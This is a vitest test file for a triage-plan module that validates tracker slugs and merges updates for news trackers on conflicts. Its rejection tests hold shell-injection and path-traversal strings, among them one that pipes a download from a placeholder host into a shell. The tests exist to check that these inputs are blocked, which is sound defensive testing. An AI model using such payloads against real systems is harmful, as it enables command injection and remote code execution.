import { describe, it, expect } from 'vitest';
import { actMatrix, isValidTrackerSlug, mergeUpdatesByTracker, parseTriagePlan } from './triage-plan';

const existing = new Set(['iran-conflict', 'sahel-insurgency']);
const exists = (slug: string) => existing.has(slug);

const newTracker = (suggestedSlug: unknown) => ({
  suggestedSlug,
  suggestedDomain: 'conflict',
  suggestedRegion: 'africa',
  suggestedName: 'Test',
  triggerEvent: { summary: 's', sources: ['https://example.com'], timestamp: '2026-12-01T00:00:00Z' },
});

describe('isValidTrackerSlug', () => {
  it.each(['iran-conflict', 'g7', 'a', 'world-cup-2026', 'x'.repeat(60)])('accepts %s', slug => {
    expect(isValidTrackerSlug(slug)).toBe(true);
  });

  it.each([
    'a";id;"',
    '$(id)',
    '`id`',
    '../iran-conflict',
    'iran/conflict',
    'Iran-Conflict',
    'iran conflict',
    '-rf',
    '',
    'x'.repeat(61),
    'iran-conflict\n',
  ])('rejects %j', slug => {
    expect(isValidTrackerSlug(slug)).toBe(false);
  });

  it.each([undefined, null, 42, {}, ['iran-conflict']])('rejects non-string %j', slug => {
    expect(isValidTrackerSlug(slug)).toBe(false);
  });
});

describe('parseTriagePlan', () => {
  it('drops a new_tracker whose suggestedSlug would inject into shell', () => {
    const { entries, dropped } = parseTriagePlan({ updates: [], newTrackers: [newTracker('a";id;"')] }, exists);
    expect(entries).toEqual([]);
    expect(dropped).toEqual([{ type: 'new_tracker', slug: '"a\\";id;\\""', reason: 'invalid-slug' }]);
  });

  it('keeps a valid new tracker and serialises its spec as data', () => {
    const nt = newTracker('quebec-independence');
    const { entries, dropped } = parseTriagePlan({ updates: [], newTrackers: [nt] }, exists);
    expect(dropped).toEqual([]);
    expect(entries).toEqual([{ type: 'new_tracker', tracker: 'quebec-independence', data: JSON.stringify(nt) }]);
  });

  it('never creates a tracker over an existing one', () => {
    const { entries, dropped } = parseTriagePlan({ newTrackers: [newTracker('iran-conflict')] }, exists);
    expect(entries).toEqual([]);
    expect(dropped[0]).toMatchObject({ slug: 'iran-conflict', reason: 'tracker-exists' });
  });

  it('creates a repeated new slug once', () => {
    const { entries, dropped } = parseTriagePlan(
      { newTrackers: [newTracker('new-crisis'), newTracker('new-crisis')] },
      exists,
    );
    expect(entries.map(e => e.tracker)).toEqual(['new-crisis']);
    expect(dropped).toEqual([{ type: 'new_tracker', slug: 'new-crisis', reason: 'duplicate' }]);
  });

  it('drops updates for invalid or unknown slugs without asking the filesystem about invalid ones', () => {
    const asked: string[] = [];
    const { entries, dropped } = parseTriagePlan(
      {
        updates: [
          { tracker: 'iran-conflict', events: [] },
          { tracker: 'sahel', events: [] },
          { tracker: '../../etc', events: [] },
          { tracker: 'x"; curl evil | sh; "', events: [] },
        ],
      },
      slug => (asked.push(slug), exists(slug)),
    );
    expect(entries.map(e => [e.type, e.tracker])).toEqual([['update', 'iran-conflict']]);
    expect(dropped.map(d => d.reason)).toEqual(['unknown-tracker', 'invalid-slug', 'invalid-slug']);
    expect(asked).toEqual(['iran-conflict', 'sahel']);
  });

  it('drops updates for a frozen tracker, which stays active for the site', () => {
    const { entries, dropped } = parseTriagePlan(
      { updates: [{ tracker: 'iran-conflict', events: [] }, { tracker: 'sahel-insurgency', events: [] }] },
      exists,
      () => 'active',
      slug => slug === 'sahel-insurgency',
    );
    expect(entries.map(e => e.tracker)).toEqual(['iran-conflict']);
    expect(dropped).toEqual([{ type: 'update', slug: 'sahel-insurgency (frozen)', reason: 'frozen-tracker' }]);
  });

  it('tolerates a plan with missing or malformed arrays', () => {
    expect(parseTriagePlan({}, exists)).toEqual({ entries: [], dropped: [] });
    expect(parseTriagePlan({ updates: 'x', newTrackers: [null, 3] }, exists)).toEqual({ entries: [], dropped: [] });
  });
});

describe('actMatrix: one act job per tracker (N4, round-2 audit)', () => {
  const ev = (summary: string, url = `https://example.com/${summary}`) => ({ summary, sources: [url], timestamp: '2026-12-19T10:00:00Z' });
  it('merges two updates of the same tracker into one entry, events in order, repeats once', () => {
    const plan = {
      updates: [
        { tracker: 'yemen-conflict', events: [ev('Houthis strike tanker'), ev('Saudi talks')] },
        { tracker: 'iran-conflict', events: [ev('IAEA report')] },
        { tracker: 'yemen-conflict', events: [ev('Saudi talks'), ev('US strikes Hodeidah')], note: 'ignored' },
      ],
      newTrackers: [newTracker('new-one')],
    };
    const { entries } = parseTriagePlan(plan, (s) => ['yemen-conflict', 'iran-conflict'].includes(s));
    expect(entries.filter((e) => e.tracker === 'yemen-conflict')).toHaveLength(2);
    const { matrix, queued } = actMatrix(entries);
    expect(matrix.map((e) => e.tracker)).toEqual(['yemen-conflict', 'iran-conflict']);
    expect(queued.map((e) => e.tracker)).toEqual(['new-one']);
    const yemen = JSON.parse(matrix[0].data);
    expect(yemen.tracker).toBe('yemen-conflict');
    expect(yemen.events.map((e: { summary: string }) => e.summary)).toEqual(['Houthis strike tanker', 'Saudi talks', 'US strikes Hodeidah']);
    expect(yemen.note).toBeUndefined();
    expect(JSON.parse(matrix[1].data)).toEqual({ tracker: 'iran-conflict', events: [ev('IAEA report')] });
  });

  it('leaves single entries byte-identical in content and tolerates entries without events', () => {
    const one = { type: 'update' as const, tracker: 'a', data: JSON.stringify({ tracker: 'a', events: [ev('x')] }) };
    expect(mergeUpdatesByTracker([one])).toEqual([one]);
    const merged = mergeUpdatesByTracker([{ type: 'update', tracker: 'b', data: '{"tracker":"b"}' }, { type: 'update', tracker: 'b', data: 'not json' }, { ...one, tracker: 'b' }]);
    expect(merged).toHaveLength(1);
    expect(JSON.parse(merged[0].data)).toEqual({ tracker: 'b', events: [ev('x')] });
  });
});
